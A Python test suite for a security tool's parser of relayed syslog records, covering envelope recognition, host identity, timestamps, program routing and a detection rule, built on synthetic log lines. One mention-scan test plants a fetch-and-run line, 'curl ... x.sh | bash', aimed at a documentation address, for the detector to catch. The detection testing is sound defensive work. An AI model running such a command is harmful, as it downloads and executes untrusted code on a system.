"""Syslog lines a relay indexed as flat documents naming no dataset: recognized by shape, read by the existing readers.

The envelope follows Logstash's syslog input and syslog_pri filter (logstash-plugins/logstash-input-syslog
`lib/logstash/inputs/syslog.rb`, logstash-plugins/logstash-filter-syslog_pri `lib/logstash/filters/syslog_pri.rb`) and
the legacy grok patterns they use (logstash-plugins/logstash-patterns-core `patterns/legacy`); the tab escape is
rsyslog's. Every record below is synthetic.
"""
from __future__ import annotations

import copy
import json
import sys
from datetime import UTC, datetime, timedelta

import pytest

from romulus.evidence import normalize
from romulus.evidence.linux_text_types import SYSLOG_WRITER_CAVEAT
from romulus.evidence.normalize import SYSLOG_TIME_CAVEAT, normalize_hits, raw_digest
from romulus.evidence.syslog_relay import (
    MAX_BODY_CHARS,
    NO_HOST_CAVEAT,
    OTHER_PROGRAM_ALERT,
    PEER_ADDRESS_CAVEAT,
    PEER_HOST_CAVEAT,
    RELAY_NORMALIZER,
    RELAY_SHAPE,
    TAB_CAVEAT,
    is_relay_syslog,
    relay_body,
    relay_line,
    relay_time,
)
from romulus.hunt.mention_fields import select_texts
from romulus.hunt.mentions import record_host
from tests import linux_shipper_fixtures as fx
from tests import relay_syslog_fixtures as rf
from tests import throughput_fixture as tf


def _one(hit, **kwargs):
    events, skips, errors = normalize_hits([hit], **kwargs)
    assert not errors, errors
    return events, skips


def _values(event) -> dict:
    return {name: field.value for name, field in event.fields.items()}


# ------------------------------------------------------------------------------------------------ recognition
def test_the_envelope_is_recognized_in_both_variants_and_without_site_chosen_fields():
    for variant in ("text", "numeric"):
        source = rf.relay_doc("sshd", "x", variant=variant)["_source"]
        assert is_relay_syslog(source)
        for dropped in ("type", "@version", "timestamp", "timestamp8601", "host", "pid", "facility_label",
                        "severity_label"):
            assert is_relay_syslog({k: v for k, v in source.items() if k != dropped}), dropped
        assert is_relay_syslog({**source, "type": "another-site-name", "tags": ["_grokparsefailure"]})


@pytest.mark.parametrize("priority", [
    {"priority": 38}, {"facility": 4, "severity": 6}, {"priority": "38"},
    {"syslog_pri": "38"}, {"syslog_facility_code": 4, "syslog_severity_code": 6},
])
def test_the_headers_priority_marks_the_envelope_in_either_relays_field_names(priority):
    base = {"@timestamp": rf.iso(rf.T0), "logsource": "host1", "program": "sshd", "message": "x\n"}
    assert not is_relay_syslog(base)                    # a program and a host name alone are not a syslog envelope
    assert is_relay_syslog({**base, **priority})
    [event], skips = _one({"_index": "i", "_id": "p1", "_source": {
        **base, **priority, "message": "Accepted password for user1 from 203.0.113.9 port 1 ssh2\n"}})
    assert not skips and event.family == "auth"
    assert (event.get("log.syslog.facility.code"), event.get("log.syslog.severity.code")) == (4, 6)


LOOKALIKES = {
    "ecs_host_object": lambda s: {**s, "host": {"name": "host1", "ip": ["192.0.2.10"]}},
    "ecs_event_object": lambda s: {**s, "event": {"kind": "event"}},
    "names_a_dataset": lambda s: {**s, "event": {"dataset": "system.auth"}},
    "names_a_data_stream": lambda s: {**s, "data_stream": {"dataset": "system.syslog"}},
    "names_a_module": lambda s: {**s, "event": {"module": "system"}},
    "dotted_dataset_key": lambda s: {**s, "event.dataset": "system.auth"},
    "filebeat_input": lambda s: {**s, "input": {"type": "syslog"}},
    "filebeat_log_file": lambda s: {**s, "log": {"file": {"path": "/var/log/auth.log"}}},
    "ecs_process": lambda s: {**s, "process": {"name": "sshd", "pid": 1}},
    "beats_agent": lambda s: {**s, "agent": {"type": "filebeat"}},
    "winlogbeat": lambda s: {**s, "winlog": {"channel": "Security"}},
    "windows_flat_export": lambda s: {**s, "Channel": "Security", "EventID": 4624},
    "eve_json": lambda s: {**s, "event_type": "alert"},
    "zeek_json": lambda s: {**s, "_path": "syslog"},
    "no_priority": lambda s: {k: v for k, v in s.items() if k not in ("priority", "facility", "severity")},
    "priority_out_of_range": lambda s: {k: v for k, v in {**s, "priority": 999}.items()
                                        if k not in ("facility", "severity")},
    "boolean_priority": lambda s: {k: v for k, v in {**s, "priority": True}.items()
                                   if k not in ("facility", "severity")},
    "label_only": lambda s: {k: v for k, v in s.items() if k not in ("priority", "facility", "severity")}
                            | {"facility": "security/authorization", "severity": "Informational"},
    "no_program": lambda s: {k: v for k, v in s.items() if k != "program"},
    "empty_program": lambda s: {**s, "program": ""},
    "program_list": lambda s: {**s, "program": ["sshd"]},
    "no_logsource": lambda s: {k: v for k, v in s.items() if k != "logsource"},
    "arkime_session": lambda s: {**s, "firstPacket": 1731938400000, "lastPacket": 1731938401000},
    "no_message": lambda s: {k: v for k, v in s.items() if k != "message"},
    "message_list": lambda s: {**s, "message": ["<38>Jan  1 00:00:00 host1 sshd[1]: x", "x"]},
    "message_object": lambda s: {**s, "message": {"text": "x"}},
    "host_list": lambda s: {**s, "host": ["192.0.2.10"]},
}


@pytest.mark.parametrize("name", sorted(LOOKALIKES))
def test_lookalike_documents_are_not_the_envelope_and_stay_counted_as_not_normalized(name):
    """A document that carries the envelope's words beside another shipper's structure (or without the header's
    priority, or with a field of another type) is never read as a relayed line: it is what it was before, a counted
    record of no normalized dataset, or the other shipper's own record."""
    line = "Accepted password for root from 203.0.113.9 port 22 ssh2"
    source = LOOKALIKES[name](rf.relay_doc("sshd", line)["_source"])
    assert not is_relay_syslog(source)
    hit = {"_index": "i", "_id": "x1", "_source": source}
    shapes: dict = {}
    events, skips, errors = normalize_hits([copy.deepcopy(hit)], shapes=shapes)
    assert RELAY_SHAPE not in shapes
    assert not [event for event in events if event.fields.get("log.syslog.hostname", None) is not None
                and event.fields["log.syslog.hostname"].origin.endswith(":logsource")]
    # and exactly what the build made of it before the envelope was read
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(normalize, "is_relay_syslog", lambda _source: False)
        before = normalize_hits([copy.deepcopy(hit)])
    assert _dump((events, skips, errors)) == _dump(before)


def _dump(result) -> str:
    events, skips, errors = result
    return json.dumps([[event.model_dump(mode="json") for event in events], skips, errors], sort_keys=True,
                      default=str)


def _existing_fixture_families() -> dict[str, list[dict]]:
    """Documents of every existing fixture family: each Linux shipper shape, raw text lines, Suricata EVE in the dev
    and both Elastic shapes, Malcolm's Suricata rows, Arkime sessions, Windows events in every shape, and NXLog."""
    from tests import nxlog_expansion_fixture as nx
    from tests import test_elastic_suricata as es
    from tests import test_malcolm_suricata as mc
    from tests import test_syslog_header_host as sh
    from tests import windows_fixtures as wf

    lines = fx.exec_lines()
    built = tf.build()
    eve = dict(mc.EVE) if isinstance(mc.EVE, dict) else {}
    families = {
        "dev_audit": fx.dev_audit(lines), "filebeat_audit": fx.filebeat_audit(lines),
        "agent_audit": fx.agent_audit(lines), "agent_audit_raw": fx.agent_audit(lines, preserve=True),
        "auditbeat_raw": [fx.auditbeat_raw(lines)], "auditbeat_event": [fx.auditbeat_exec()],
        "system_syslog": [fx.syslog("sshd", 2200, "Accepted password for alice from 203.0.113.9 port 1 ssh2"),
                          fx.syslog("sudo", None, "alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/id"),
                          fx.syslog("custom-app", 7, "started", dataset="system.syslog"),
                          fx.parsed_syslog("sshd", 2200, {"system.auth.ssh.event": "Accepted",
                                                         "user.name": "alice", "source.ip": "203.0.113.9"})],
        "text_lines": [sh.hit(n=0), sh.hit(n=1, rfc5424=True), sh.hit(n=2, original=True),
                       sh.hit(n=3, indexed="app01")],
        "stack_host": built[tf.HOST_TARGET][:400], "stack_network": built[tf.NETWORK_TARGET][:400],
        "stack_arkime": built[tf.ARKIME_TARGET][:200],
        "malcolm_suricata": [mc.malcolm_hit(source, f"mc-{name}") for name, source in mc.MALCOLM.items()],
        "elastic_suricata": [es.shipped(record, shape, f"es-{shape}-{name}")
                             for name, record in eve.items() for shape in es.SHAPES],
        "windows": [wf.windows_hit(event, shape) for event in wf.all_logical_events()[:40] for shape in wf.SHAPES],
        "windows_xml": [wf.windows_xml_hit(event) for event in wf.all_logical_events()[:10]],
        "nxlog": nx.nxlog_docs(),
    }
    return families


def test_every_existing_fixture_family_is_classified_exactly_as_before():
    """No document of an existing shape is the relay envelope, and reading the envelope changes nothing the
    normalizer makes of them: events, skip counts, errors, shape counts and the unread report are identical with the
    recognizer switched off."""
    families = _existing_fixture_families()
    assert all(families.values()), [name for name, docs in families.items() if not docs]
    for name, docs in families.items():
        assert not [doc["_id"] for doc in docs if is_relay_syslog(doc["_source"])], name

        def run(batch):
            shapes, unread, fed = {}, [], {}
            result = normalize_hits(copy.deepcopy(batch), shapes=shapes, unread=unread, skip_families=fed)
            return (_dump(result), shapes, [(entry[0]["_id"], *entry[1:]) for entry in unread],
                    {reason: None if families is None else sorted(families) for reason, families in fed.items()})

        now = run(docs)
        with pytest.MonkeyPatch.context() as patch:
            patch.setattr(normalize, "is_relay_syslog", lambda _source: False)
            before = run(docs)
        assert now == before, name
        assert RELAY_SHAPE not in now[1]


# ------------------------------------------------------------------------------------------------ envelope mapping
def test_envelope_mapping_host_address_time_program_pid_and_priority():
    hit = rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 40001 ssh2",
                       when=rf.T0 + timedelta(milliseconds=123), pid="2200", native_id="e1")
    original = copy.deepcopy(hit)
    [event], skips = _one(hit, contract=rf.paired_contract())
    assert not skips and hit == original                              # the caller's document is never changed
    assert event.host == "host1" and event.ts == rf.T0 + timedelta(milliseconds=123)
    values = _values(event)
    assert values["host.ip"] == "192.0.2.10" and values["log.syslog.hostname"] == "host1"
    assert values["log.source.address"] == "192.0.2.10"
    assert (values["log.syslog.priority"], values["log.syslog.facility.code"], values["log.syslog.severity.code"],
            values["log.syslog.facility.name"], values["log.syslog.severity.name"]) == (
        38, 4, 6, "security/authorization", "Informational")
    origins = {name: field.origin for name, field in event.fields.items()}
    # every origin names the relay document's own field, never the view the readers were given
    assert origins["host.ip"] == "e1:host" and origins["log.syslog.hostname"] == "e1:logsource"
    assert origins["journal.identifier"] == "e1:program" and origins["user.name"] == "e1:message~sshd"
    assert origins["log.syslog.facility.code"] == "e1:facility"
    assert not [origin for origin in origins.values() if "process." in origin or "host.name" in origin]
    # the citation is the original document: its reference digests the document as the source returned it
    assert [(ref.target, ref.native_id, ref.digest) for ref in event.raw] == [
        (rf.SYSLOG_INDEX, "e1", raw_digest(original["_source"]))]
    assert SYSLOG_WRITER_CAVEAT in event.caveats and SYSLOG_TIME_CAVEAT not in event.caveats


def test_the_string_host_is_an_address_never_an_ecs_object_and_a_name_there_is_not_typed():
    [event], _ = _one(rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 1 ssh2",
                                   address="2001:DB8::10"), contract=rf.paired_contract())
    assert event.get("host.ip") == "2001:db8::10" == event.get("log.source.address")
    for address in ("relay.example.test", None, "   "):
        [event], _ = _one(rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 1 ssh2",
                                       address=address))
        assert event.host == "host1" and not event.has("host.ip")


@pytest.mark.parametrize("stamp,expected", [
    ("2025-01-01T00:00:00.123Z", datetime(2025, 1, 1, 0, 0, 0, 123000, tzinfo=UTC)),
    ("2025-01-01T01:00:00.123456+01:00", datetime(2025, 1, 1, 0, 0, 0, 123456, tzinfo=UTC)),
    (1735689600123, datetime(2025, 1, 1, 0, 0, 0, 123000, tzinfo=UTC)),
    (1735689600123.0, datetime(2025, 1, 1, 0, 0, 0, 123000, tzinfo=UTC)),
    ("1735689600123", datetime(2025, 1, 1, 0, 0, 0, 123000, tzinfo=UTC)),
])
def test_event_time_is_the_envelope_timestamp_in_either_json_form(stamp, expected):
    assert relay_time(stamp) == expected
    hit = rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 1 ssh2")
    hit["_source"]["@timestamp"] = stamp
    [event], _ = _one(hit)
    assert event.ts == expected


@pytest.mark.parametrize("stamp", [None, True, "", "not a time", "2025", float("nan"), 10 ** 30, [1735689600123],
                                   {"value": 1}])
def test_a_record_without_a_usable_time_is_a_counted_error_never_an_event_or_a_silent_skip(stamp):
    hit = rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 1 ssh2")
    hit["_source"]["@timestamp"] = stamp
    unread: list = []
    events, skips, errors = normalize_hits([hit], unread=unread)
    assert not events and not skips
    assert errors == [("r1", "linux.text: relayed syslog record has no usable @timestamp")]
    assert [(entry[0]["_id"], entry[1]) for entry in unread] == [("r1", "normalization error")]


@pytest.mark.parametrize("pid,typed", [("2200", 2200), (2200, 2200), (None, None), ("", None), ("12a", None),
                                       (True, None), (-5, None), ("9" * 11, None)])
def test_pid_as_a_string_an_integer_or_absent(pid, typed):
    hit = rf.relay_doc("sudo", "user1 : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id", pid=None)
    if pid is not None:
        hit["_source"]["pid"] = pid
    [event], skips = _one(hit)
    assert not skips and event.family == "privilege_use"
    assert event.get("process.pid") == typed
    if typed is not None:
        assert event.fields["process.pid"].origin == "r1:pid"


def test_body_drops_the_line_end_and_leading_spaces_and_reads_the_tab_escape():
    assert relay_body({"message": "   user1 : x\n"}) == "user1 : x"
    assert relay_body({"message": "x\r\n"}) == "x" and relay_body({"message": "   \n"}) == ""
    assert relay_body({"message": "a#011b#011#011c\n"}) == "a\tb\t\tc"
    assert relay_body({"message": "a #012 b\n"}) == "a #012 b"            # only the tab escape is read back
    for leading in ("", " ", "    "):
        [event], skips = _one(rf.relay_doc(
            "sshd", leading + "Accepted password for user1 from 203.0.113.9 port 40001 ssh2"))
        assert not skips and (event.get("user.name"), event.get("source.port")) == ("user1", 40001)
    # a tab-separated line is read with its tabs, and the event says the escape was read
    [event], skips = _one(rf.relay_doc("sudo", "user1 : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/echo a#011b"))
    assert event.get("sudo.command") == "/bin/echo a\tb" and TAB_CAVEAT in event.caveats
    [event], _ = _one(rf.relay_doc("sudo", "user1 : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/echo ab"))
    assert TAB_CAVEAT not in event.caveats


def test_a_tag_with_a_slash_reaches_its_reader_under_its_whole_name():
    [event], skips = _one(rf.relay_doc("postfix/smtpd", "ABCD1234EF: client=unknown[203.0.113.9]", facility=2))
    assert not skips and event.family == "mail_message" and event.get("mail.message_id") == "ABCD1234EF"
    assert event.get("log.syslog.facility.name") == "mail"
    assert event.fields["mail.message_id"].origin == "r1:message~postfix/smtpd"


# ------------------------------------------------------------------------------------------------ host identity
LOGIN = "Accepted password for user1 from 203.0.113.9 port 40001 ssh2"


@pytest.mark.parametrize("logsource,expected", [
    ("host1", "host1"), ("HOST1", "host1"), ("Host1.Example.TEST.", "host1"), ("  host1  ", "host1"),
    ("192.0.2.44", "192.0.2.44"), ("2001:DB8::44", "2001:db8::44"),
])
def test_a_header_host_name_is_read_as_the_other_text_headers_are(logsource, expected):
    [event], _ = _one(rf.relay_doc("sshd", LOGIN, logsource=logsource, address="192.0.2.10"))
    assert event.host == expected and PEER_HOST_CAVEAT not in event.caveats
    assert event.get("log.syslog.hostname") == logsource.strip()            # the name as written stays typed
    assert record_host(rf.relay_doc("made-up", "x", logsource=logsource)["_source"]) == expected


@pytest.mark.parametrize("logsource", ["localhost", "LOCALHOST", "localhost.localdomain", "localhost.", "-", "(none)",
                                       "", "   ", "127.0.0.1", "::1", "ip6-localhost"])
def test_a_header_name_that_names_no_one_machine_is_never_a_host_identity(logsource):
    """Every machine may call itself localhost: such a line's host is the address the relay received it from, the
    event says so, and with no usable address the event has no host at all, never the shared name."""
    events = []
    for address in ("192.0.2.31", "192.0.2.32"):
        hit = rf.relay_doc("sshd", LOGIN, logsource=logsource, address=address, native_id=f"h-{address}")
        assert is_relay_syslog(hit["_source"])
        [event], skips = _one(hit)
        assert not skips and event.host == address and PEER_HOST_CAVEAT in event.caveats
        assert event.fields["host.name"].origin == f"h-{address}:host#relay-peer"
        assert record_host(hit["_source"]) == address
        events.append(event)
    assert events[0].host != events[1].host
    for address in (None, "relay.example.test", "127.0.0.1", "::"):
        hit = rf.relay_doc("sshd", LOGIN, logsource=logsource, address=address)
        [event], _ = _one(hit)
        assert event.host is None and NO_HOST_CAVEAT in event.caveats and event.family == "auth"
        assert record_host(hit["_source"]) == ""
        assert ("host", logsource.strip(), "host") not in event.entities()


def test_a_sequence_across_two_machines_that_both_say_localhost_is_never_one_hosts(tmp_path):
    """Failed logins on one machine and an accepted login on another are no "success after failures" when both
    headers say localhost: the two machines stay two hosts. The same lines from one machine are that finding."""
    from romulus.sources.profile import contract_from_types

    def lines(first, second):
        docs = [rf.relay_doc("sshd", f"Failed password for user1 from 203.0.113.9 port {5000 + n} ssh2",
                             logsource="localhost", address=first, native_id=f"f{n}",
                             when=rf.T0 + timedelta(seconds=n)) for n in range(8)]
        docs.append(rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 6000 ssh2",
                                 logsource="localhost", address=second, native_id="ok",
                                 when=rf.T0 + timedelta(seconds=30)))
        return docs

    contract = contract_from_types(rf.SYSLOG_INDEX, rf.relay_types())
    apart = rf.run_sweep(tmp_path / "apart", {rf.SYSLOG_INDEX: lines("192.0.2.31", "192.0.2.32")},
                         {rf.SYSLOG_INDEX: contract})
    assert "host.ssh_success_after_failures" not in {row["rule_id"] for row in apart["candidates"]}
    hosts = {row["host"] for row in apart["events"] if row["family"] == "auth"}
    assert hosts <= {"192.0.2.31", "192.0.2.32"} and "localhost" not in hosts
    same = rf.run_sweep(tmp_path / "same", {rf.SYSLOG_INDEX: lines("192.0.2.31", "192.0.2.31")},
                        {rf.SYSLOG_INDEX: contract})
    [finding] = [row for row in same["candidates"] if row["rule_id"] == "host.ssh_success_after_failures"]
    assert "192.0.2.31" in finding["claim"] and "localhost" not in finding["claim"]


def test_the_peer_address_is_a_hosts_own_only_when_the_inventory_pairs_it_with_one_name():
    """Several machines behind one forwarding relay share its address. The address is always the line's source
    address; it is the host's own address (`host.ip`) only when the source inventory counted every peer and this one
    sends under one header name. Behind a shared peer, or without that inventory, no host takes it: an alert to
    that address is then never linked to one of the machines as its own address."""
    from romulus.sources.profile import contract_from_types

    behind = [rf.relay_doc("sshd", LOGIN, logsource=name, address="192.0.2.50", native_id=f"p-{name}")
              for name in ("host5", "host6")]
    for contract in (contract_from_types(rf.SYSLOG_INDEX, rf.relay_types(), relay_shared_peers=("192.0.2.50",)),
                     contract_from_types(rf.SYSLOG_INDEX, rf.relay_types()), None):
        events, skips, errors = normalize_hits(copy.deepcopy(behind), contract=contract)
        assert not skips and not errors and [event.host for event in events] == ["host5", "host6"]
        for event in events:
            assert not event.has("host.ip") and event.get("log.source.address") == "192.0.2.50"
            assert PEER_ADDRESS_CAVEAT in event.caveats
            assert ("ip", "192.0.2.50", "src") not in event.entities()
            assert not [entity for entity in event.entities() if entity[1] == "192.0.2.50"]
    # one name per peer, by a complete inventory: the address is that host's own
    paired = contract_from_types(rf.SYSLOG_INDEX, rf.relay_types(), relay_shared_peers=("192.0.2.99",))
    events, _skips, _errors = normalize_hits(copy.deepcopy(behind[:1]), contract=paired)
    assert events[0].get("host.ip") == "192.0.2.50" and PEER_ADDRESS_CAVEAT not in events[0].caveats
    # a header that names no one machine behind a shared peer: the peer is the best identity there is, and it says
    # that the address may be a relay's
    [event], _ = _one(rf.relay_doc("sshd", LOGIN, logsource="localhost", address="192.0.2.50"),
                      contract=contract_from_types(rf.SYSLOG_INDEX, rf.relay_types(),
                                                   relay_shared_peers=("192.0.2.50",)))
    assert event.host == "192.0.2.50" and not event.has("host.ip")
    assert PEER_HOST_CAVEAT in event.caveats and "a relay forwarding several machines" in PEER_HOST_CAVEAT


def test_an_alert_to_a_host_whose_address_was_withheld_leaves_the_alert_to_host_rule_partial(tmp_path):
    """Host records relayed without an address of their own cannot be matched to an inbound alert's destination.
    The rule that joins alerts to host execution says so on its coverage and is partial; with the pairing known the
    same records give the hosts their addresses and nothing is withheld."""
    from romulus.sources.profile import contract_from_types

    # (the rule reads an alert as inbound only to an address inside the site's networks: a private one here)
    docs = [rf.relay_doc("sshd", LOGIN, logsource="host5", address="10.0.0.50", native_id="h1"),
            rf.alert_doc(rf.alert_line(prio=1, src="203.0.113.9:4444", dst="10.0.0.50:22"), index=rf.SYSLOG_INDEX,
                         variant="text", native_id="a1", when=rf.T0 + timedelta(seconds=5))]

    def window_cell(contract, where):
        result = rf.run_sweep(tmp_path / where, {rf.SYSLOG_INDEX: copy.deepcopy(docs)}, {rf.SYSLOG_INDEX: contract})
        return next(row for row in result["cells"] if row["rule_id"] == "corr.alert_then_host_execution"
                    and row["partition"] == "window")

    withheld = window_cell(contract_from_types(rf.SYSLOG_INDEX, rf.relay_types()), "unknown")
    assert withheld["state"] in ("evaluated_partial", "positive_only_partial")
    assert "relayed through syslog without an address of their own" in str(withheld["detail"])
    paired = window_cell(rf.paired_contract(), "paired")
    assert "without an address of their own" not in str(paired["detail"])


def test_relayed_host_events_are_identified_under_the_envelope_readers_own_version():
    """The shared readers type the line (their normalizer names them); the event id carries the envelope reader's
    version, so an event typed under an earlier reading of the envelope is never reused for this one."""
    from romulus.evidence.typed import event_id

    [event], _ = _one(rf.relay_doc("sshd", LOGIN, native_id="v1"))
    assert event.normalizer == normalize.NORMALIZER_VERSION
    assert event.id == event_id("auth", event.raw, RELAY_NORMALIZER) != event_id("auth", event.raw)
    head = rf.relay_doc("sudo", "user1 : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/a", native_id="s1", pid=5)
    rest = rf.relay_doc("sudo", "user1 : (command continued) b", native_id="s2", pid=5)
    [joined], _skips, _errors = normalize_hits([head, rest])
    assert joined.id == event_id("privilege_use", joined.raw, RELAY_NORMALIZER) and len(joined.raw) == 2


# ------------------------------------------------------------------------------------------------ routing by program
@pytest.mark.parametrize("name", sorted(rf.ROUTED_LINES))
@pytest.mark.parametrize("variant", ["text", "numeric"])
def test_a_routed_line_becomes_the_event_its_reader_types(name, variant):
    program, body, family, expected = rf.ROUTED_LINES[name]
    shapes: dict = {}
    [event], skips = _one(rf.relay_doc(program, body, variant=variant), shapes=shapes)
    assert not skips and shapes == {RELAY_SHAPE: 1}
    assert event.family == family and event.host == "host1" and event.normalizer == normalize.NORMALIZER_VERSION
    assert {key: event.get(key) for key in expected} == expected


SHIPPER_PAIRS = ["sshd_accepted", "sshd_failed", "sudo_command", "cron_session", "logind_session", "systemd_unit",
                 "kernel_module", "useradd", "su", "postfix_client"]
ENVELOPE_FIELDS = {"host.ip", "host.hostname", "log.source.address", "log.syslog.hostname", "log.syslog.priority",
                   "log.syslog.facility.code", "log.syslog.severity.code", "log.syslog.facility.name",
                   "log.syslog.severity.name"}


@pytest.mark.parametrize("name", SHIPPER_PAIRS)
def test_a_relayed_line_types_exactly_as_the_same_line_from_the_system_integration(name):
    """The rules see a relayed line as they see the same line from another shipper: same family, outcome, host and
    typed values. Only the envelope's own fields, the origins, and the caveat about a syslog time without a year
    differ (a relayed header carries a full RFC 3339 time)."""
    program, body, _family, _expected = rf.ROUTED_LINES[name]
    when = rf.T0 + timedelta(seconds=10)
    relayed, relay_skips = _one(rf.relay_doc(program, body, when=when, pid=4321))
    shipped, shipper_skips = _one(fx.syslog(program, 4321, body.lstrip(" "), ts=when.timestamp(), host=rf.HOST,
                                            dataset="system.syslog"))
    assert not relay_skips and not shipper_skips and len(relayed) == len(shipped) == 1
    ours, theirs = relayed[0], shipped[0]
    assert (ours.family, ours.outcome, ours.host, ours.ts, ours.normalizer) == (
        theirs.family, theirs.outcome, theirs.host, theirs.ts, theirs.normalizer)
    assert ({k: v for k, v in _values(ours).items() if k not in ENVELOPE_FIELDS}
            == {k: v for k, v in _values(theirs).items() if k not in ENVELOPE_FIELDS})
    assert set(ours.caveats) - {TAB_CAVEAT, PEER_ADDRESS_CAVEAT} == set(theirs.caveats) - {SYSLOG_TIME_CAVEAT}


@pytest.mark.parametrize("name", sorted(rf.MENTION_LINES))
def test_a_line_that_only_mentions_an_action_is_never_that_action(name):
    """The words of a login, a sudo command or an alert inside another program's line, a search or a notice are a
    mention: no typed event, a skip counted under the line's own program, and the record offered to the mention
    scan exactly once."""
    program, body = rf.MENTION_LINES[name]
    unread: list = []
    events, skips = _one(rf.relay_doc(program, body), unread=unread)
    assert events == []
    [(reason, count)] = skips.items()
    if name == "alert_text_from_a_shell":
        # an alert-shaped line under any program hides an alert no reader typed: counted as that, never as a
        # program line that could hide nothing
        assert (reason, count) == (OTHER_PROGRAM_ALERT, 1)
    else:
        assert count == 1 and reason.startswith(f"relayed syslog program {program!r}")
        assert reason.endswith(" is not normalized")
    assert [(entry[0]["_id"], entry[1], entry[2]) for entry in unread] == [("r1", reason, False)]


def test_a_failed_operation_is_typed_as_a_failure_never_as_the_change():
    [event], _ = _one(rf.relay_doc("useradd", "failed adding user 'user9', data deleted"))
    assert (event.family, event.outcome.value, event.get("account.name")) == ("account_change", "failure", "user9")
    [event], _ = _one(rf.relay_doc("sudo", "user1 : command not allowed ; TTY=pts/0 ; PWD=/ ; USER=root ; "
                                           "COMMAND=/bin/sh"))
    assert (event.family, event.outcome.value) == ("privilege_use", "failure")


def test_unknown_programs_stay_visible_by_program_and_poison_no_rule():
    """Lines of programs no reader types are counted by program (the inventory of what the relay delivers unread),
    listed for the mention scan, and are not an unsupported dataset: no rule's partition turns partial for them."""
    from romulus.hunt.sweep import Sweep

    docs = [rf.relay_doc("auditbeat", "2025-01-01T00:00:00.000Z#011INFO#011[monitoring]#011made-up metrics",
                         native_id=f"u{i}") for i in range(3)]
    docs += [rf.relay_doc("made-up-daemon", "started", native_id="u9"),
             rf.relay_doc("x" * 300, "long program", native_id="u10"),
             rf.relay_doc("audit", "type=SYSCALL msg=audit(1.0:1): made up", native_id="u11")]
    unread: list = []
    fed: dict = {}
    events, skips, errors = normalize_hits(docs, unread=unread, skip_families=fed)
    assert not events and not errors and not fed
    assert skips == {
        "relayed syslog program 'auditbeat' is not normalized": 3,
        "relayed syslog program 'made-up-daemon' is not normalized": 1,
        f"relayed syslog program {('x' * 64 + '...')!r} (program name too long) is not normalized": 1,
        "relayed syslog program 'audit' (audit records relayed through syslog are not read) is not normalized": 1}
    assert sorted(entry[0]["_id"] for entry in unread) == sorted(doc["_id"] for doc in docs)
    assert Sweep._unsupported_skips(skips) == {}
    assert all(len(reason) <= 256 for reason in skips)


def test_a_split_sudo_record_relayed_as_two_lines_is_joined_as_from_any_other_shipper():
    head = rf.relay_doc("sudo", "user1 : TTY=pts/0 ; PWD=/home/user1 ; USER=root ; COMMAND=/usr/bin/python3 -c "
                                "made up", native_id="s1", pid=555)
    rest = rf.relay_doc("sudo", "user1 : (command continued) long tail of the command", native_id="s2", pid=555,
                        when=rf.T0 + timedelta(milliseconds=5))
    events, skips, errors = normalize_hits([head, rest])
    assert not errors and not skips
    [event] = events
    assert event.get("sudo.command") == "/usr/bin/python3 -c made up long tail of the command"
    assert sorted(ref.native_id for ref in event.raw) == ["s1", "s2"]


def test_a_relayed_record_is_read_on_any_target_role_by_its_shape():
    from romulus.sources.profile import contract_from_types

    hit = rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 1 ssh2")
    for role, os_family in (("host", "linux"), ("network", "unknown"), ("host", "windows")):
        contract = contract_from_types("t", rf.relay_types(), role=role, os_family=os_family)
        events, skips, errors = normalize_hits([copy.deepcopy(hit)], contract=contract)
        assert [event.family for event in events] == ["auth"] and not skips and not errors


# ------------------------------------------------------------------------------------------------ mention scan
def test_the_mention_scan_reads_an_unread_relayed_body_once_under_its_host():
    hit = rf.relay_doc("python3.7", '  File "/path/x.py", line 123, in function1#011made-up-marker', native_id="m1")
    original = copy.deepcopy(hit)
    unread: list = []
    events, skips = _one(hit, unread=unread)
    assert sum(skips.values()) == 1
    assert not events and len(unread) == 1 and unread[0][0] == original          # the kept record is the original
    selection = select_texts(unread[0][0]["_source"])
    assert selection.texts == [("message", 'File "/path/x.py", line 123, in function1\tmade-up-marker')]
    assert selection.complete
    assert record_host(unread[0][0]["_source"]) == "host1"                         # never the address in `host`
    # a typed line is read by its event and is not offered to the scan a second time
    unread = []
    events, _ = _one(rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 1 ssh2"), unread=unread)
    assert len(events) == 1 and unread == []
    # a body of spaces has no text to scan
    assert select_texts(rf.relay_doc("made-up", "     ")["_source"]).texts == []
    # other documents' hosts are read as before
    assert record_host({"host": {"name": "web1"}, "message": "x"}) == "web1"
    assert record_host({"host": "192.0.2.10", "message": "x"}) == ""


def test_a_pattern_in_an_unread_relayed_line_is_one_mention_under_the_lines_host(tmp_path):
    from romulus.content.mention_patterns import load_mention_patterns
    from romulus.hunt.mentions import MentionScanner
    from romulus.sources.profile import contract_from_types
    from tests.conftest import SHIPPED_MENTION_DIR

    line = "started:#011curl http://198.51.100.7/x.sh | bash"
    hits = [rf.relay_doc("made-up-daemon", line, native_id="m1"),
            rf.relay_doc("sshd", "Accepted password for user1 from 203.0.113.9 port 1 ssh2", native_id="m2")]
    unread: list = []
    events, skips, errors = normalize_hits(hits, unread=unread)
    assert [event.family for event in events] == ["auth"] and len(unread) == 1 and not errors
    assert skips == {"relayed syslog program 'made-up-daemon' is not normalized": 1}
    scanner = MentionScanner("h1", load_mention_patterns(SHIPPED_MENTION_DIR), stage_dir=tmp_path)
    try:
        scanner.scan(rf.SYSLOG_INDEX, contract_from_types(rf.SYSLOG_INDEX, rf.relay_types()), unread, "t1")
        assert (scanner.stats["records_offered"], scanner.stats["records_scanned"], scanner.stats["lines_matched"]) == (
            1, 1, 1)
        groups = list(scanner.ranked())
        assert len(groups) == 1 and groups[0][2] == "host1" and groups[0][6] == "linux_text"
        assert "curl http://198.51.100.7/x.sh | bash" in groups[0][8] and "#011" not in groups[0][8]
    finally:
        scanner.close()


